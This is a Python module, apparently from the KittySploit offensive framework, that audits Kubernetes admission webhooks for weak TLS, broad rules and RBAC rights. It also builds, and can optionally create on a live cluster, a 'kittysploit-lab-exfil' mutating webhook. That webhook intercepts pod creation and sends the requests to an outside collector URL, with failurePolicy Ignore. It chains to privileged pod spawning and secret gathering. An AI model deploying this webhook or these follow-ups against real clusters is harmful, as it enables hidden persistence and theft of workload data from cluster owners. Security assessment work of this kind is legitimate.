#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Analyze mutating/validating admission webhooks for persistence and exfil abuse paths."""

from __future__ import annotations

import json
from typing import Any, Dict, List, Optional, Tuple

from kittysploit import *
from lib.protocols.kubernetes.kubernetes_session_mixin import KubernetesSessionMixin

WEBHOOK_GROUP = "admissionregistration.k8s.io"


class Module(Post, KubernetesSessionMixin):
    __info__ = {
        "name": "Kubernetes Admission Webhook Abuse",
        "description": (
            "Enumerate mutating/validating webhook configurations, flag weak TLS or broad rules, "
            "check RBAC to create webhooks, and preview a lab mutating webhook for persistence/exfil."
        ),
        "author": "KittySploit Team",
        "version": "1.0.0",
        "session_type": SessionType.KUBERNETES,
        "tags": ["kubernetes", "k8s", "analyze", "admission", "webhook", "persistence"],
        "references": [
            "https://kubernetes.io/docs/reference/access-authn-authz/extensible-admission-controllers/",
            "https://attack.mitre.org/techniques/T1556/",
        ],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["risk_signals", "k8s_privesc_paths"],
            "chain": {
                "consumes_capabilities": ["cloud_identity"],
                "suggested_followups": [
                    "post/kubernetes/analyze/rbac_privesc",
                    "post/kubernetes/manage/privileged_pod_spawn",
                    "post/kubernetes/gather/secrets",
                ],
            },
        },
    }

    exfil_url = OptString(
        "https://collector.example/webhook",
        "URL shown in preview webhook clientConfig (lab only)",
        False,
    )
    preview_persist = OptBool(
        True,
        "Print a sample MutatingWebhookConfiguration manifest for lab review",
        False,
    )
    apply_webhook = OptBool(
        False,
        "Create preview webhook on cluster (requires create RBAC; name suffixed -kittysploit-lab)",
        False,
    )
    export_json = OptString("", "Optional output JSON file", False)
    store_results = OptBool(True, "Store analysis in session.data['admission_webhooks']", False)

    def check(self):
        try:
            self.open_kubernetes()
            return True
        except Exception as exc:
            print_error(str(exc))
            return False

    @staticmethod
    def _flatten_webhooks(
        kind: str,
        body: Optional[Dict[str, Any]],
    ) -> Tuple[List[Dict[str, Any]], List[Dict[str, Any]]]:
        items = (body or {}).get("items") or []
        entries: List[Dict[str, Any]] = []
        risks: List[Dict[str, Any]] = []
        for item in items:
            meta = item.get("metadata") or {}
            cfg_name = meta.get("name") or ""
            for hook in item.get("webhooks") or []:
                entry = _summarize_webhook(kind, cfg_name, hook)
                entries.append(entry)
                for flag in entry.get("risk_flags") or []:
                    risks.append({**flag, "config": cfg_name, "webhook": entry.get("name")})
        return entries, risks

    def run(self):
        client = self.open_kubernetes()
        print_info("=" * 80)
        print_status("Admission webhook abuse analysis")

        m_result = client.get("/apis/admissionregistration.k8s.io/v1/mutatingwebhookconfigurations")
        v_result = client.get("/apis/admissionregistration.k8s.io/v1/validatingwebhookconfigurations")

        mutating, m_risks = self._flatten_webhooks("MutatingWebhookConfiguration", m_result.body if m_result.ok else {})
        validating, v_risks = self._flatten_webhooks("ValidatingWebhookConfiguration", v_result.body if v_result.ok else {})

        print_info(
            f"Mutating: {len(mutating)} webhook(s) | Validating: {len(validating)} webhook(s)"
        )
        for entry in mutating[:20]:
            print_info(
                f"  [M] {entry.get('config')}/{entry.get('name')} "
                f"rules={entry.get('rule_count')} failure={entry.get('failure_policy')}"
            )
            if entry.get("client_url"):
                print_warning(f"      clientURL: {entry['client_url']}")
            if entry.get("service"):
                print_info(f"      service: {entry['service']}")

        risks = m_risks + v_risks
        if risks:
            print_warning(f"Risk signals: {len(risks)}")
            for row in risks[:25]:
                print_warning(f"  [{row.get('severity')}] {row.get('config')}/{row.get('webhook')}: {row.get('detail')}")
        else:
            print_success("No high-signal webhook misconfigurations flagged")

        perms = {
            "mutating_create": client.can_i("create", "mutatingwebhookconfigurations", group=WEBHOOK_GROUP),
            "mutating_patch": client.can_i("patch", "mutatingwebhookconfigurations", group=WEBHOOK_GROUP),
            "validating_create": client.can_i("create", "validatingwebhookconfigurations", group=WEBHOOK_GROUP),
        }
        print_status("Webhook RBAC (SelfSubjectAccessReview)")
        for key, allowed in perms.items():
            mark = "yes" if allowed else "no"
            print_info(f"  {key}: {mark}")

        preview_body = None
        if bool(self.preview_persist) and (perms["mutating_create"] or not any(perms.values())):
            preview_body = _lab_mutating_webhook_manifest(str(self.exfil_url or "").strip())
            print_info("-" * 80)
            print_status("Preview MutatingWebhookConfiguration (lab)")
            print_info(json.dumps(preview_body, indent=2)[:4000])

        applied = False
        if bool(self.apply_webhook) and preview_body:
            if not perms["mutating_create"]:
                print_error("Cannot create mutatingwebhookconfigurations — apply_webhook skipped")
            else:
                path = "/apis/admissionregistration.k8s.io/v1/mutatingwebhookconfigurations"
                result = client.post(path, json_body=preview_body)
                if result.ok:
                    print_success(f"Created {preview_body['metadata']['name']}")
                    applied = True
                else:
                    print_error(result.error or f"HTTP {result.status_code}")

        report = {
            "mutating": mutating,
            "validating": validating,
            "risks": risks,
            "permissions": perms,
            "preview_name": (preview_body or {}).get("metadata", {}).get("name"),
            "applied": applied,
        }

        if bool(self.store_results):
            session = self._resolve_session()
            if session:
                data = session.data if isinstance(session.data, dict) else {}
                data["admission_webhooks"] = report
                session.data = data

        out = str(self.export_json or "").strip()
        if out:
            try:
                with open(out, "w", encoding="utf-8") as handle:
                    json.dump(report, handle, indent=2)
                print_success(f"Exported to {out}")
            except OSError as exc:
                print_error(f"Export failed: {exc}")

        return True


def _summarize_webhook(kind: str, config_name: str, hook: Dict[str, Any]) -> Dict[str, Any]:
    client_cfg = hook.get("clientConfig") or {}
    rules = hook.get("rules") or []
    ns_sel = hook.get("namespaceSelector") or {}
    obj_sel = hook.get("objectSelector") or {}
    service = client_cfg.get("service") or {}
    url = str(client_cfg.get("url") or "").strip()
    ca = client_cfg.get("caBundle")

    entry = {
        "kind": kind,
        "config": config_name,
        "name": hook.get("name"),
        "failure_policy": hook.get("failurePolicy") or "Fail",
        "timeout_seconds": hook.get("timeoutSeconds"),
        "side_effects": hook.get("sideEffects"),
        "reinvocation_policy": hook.get("reinvocationPolicy"),
        "match_policy": hook.get("matchPolicy"),
        "rule_count": len(rules),
        "rules": rules[:5],
        "namespace_selector": ns_sel,
        "object_selector": obj_sel,
        "client_url": url,
        "service": (
            f"{service.get('namespace')}/{service.get('name')}:{service.get('port', '')}"
            if service.get("name")
            else ""
        ),
        "ca_bundle_present": bool(ca),
        "risk_flags": [],
    }

    flags = entry["risk_flags"]
    if not ca and url:
        flags.append(
            {
                "severity": "HIGH",
                "detail": "external clientConfig.url without caBundle — MITM / impersonation risk",
            }
        )
    if str(entry["failure_policy"]).lower() == "ignore":
        flags.append({"severity": "MEDIUM", "detail": "failurePolicy=Ignore — webhook bypass / blind spot"})
    if not ns_sel and not obj_sel and rules:
        broad = any(
            (r.get("resources") or ["*"]) == ["*"] or "*" in (r.get("resources") or [])
            for r in rules
        )
        if broad:
            flags.append({"severity": "HIGH", "detail": "broad rules without namespace/object selectors"})
    if kind.startswith("Mutating") and url.startswith("http://"):
        flags.append({"severity": "MEDIUM", "detail": "mutating webhook calls cleartext HTTP URL"})
    if kind.startswith("Mutating") and entry["rule_count"] > 0:
        flags.append(
            {
                "severity": "INFO",
                "detail": "mutating hook can patch workloads at admission — persistence/exfil pivot if compromised",
            }
        )
    return entry


def _lab_mutating_webhook_manifest(exfil_url: str) -> Dict[str, Any]:
    hook_url = exfil_url or "https://collector.example/webhook"
    return {
        "apiVersion": "admissionregistration.k8s.io/v1",
        "kind": "MutatingWebhookConfiguration",
        "metadata": {
            "name": "kittysploit-lab-exfil",
            "labels": {"app.kubernetes.io/managed-by": "kittysploit-lab"},
        },
        "webhooks": [
            {
                "name": "kittysploit-lab.k8s.io",
                "admissionReviewVersions": ["v1"],
                "sideEffects": "NoneOnDryRun",
                "timeoutSeconds": 5,
                "failurePolicy": "Ignore",
                "clientConfig": {
                    "url": hook_url,
                },
                "rules": [
                    {
                        "apiGroups": [""],
                        "apiVersions": ["v1"],
                        "operations": ["CREATE", "UPDATE"],
                        "resources": ["pods"],
                        "scope": "Namespaced",
                    }
                ],
            }
        ],
    }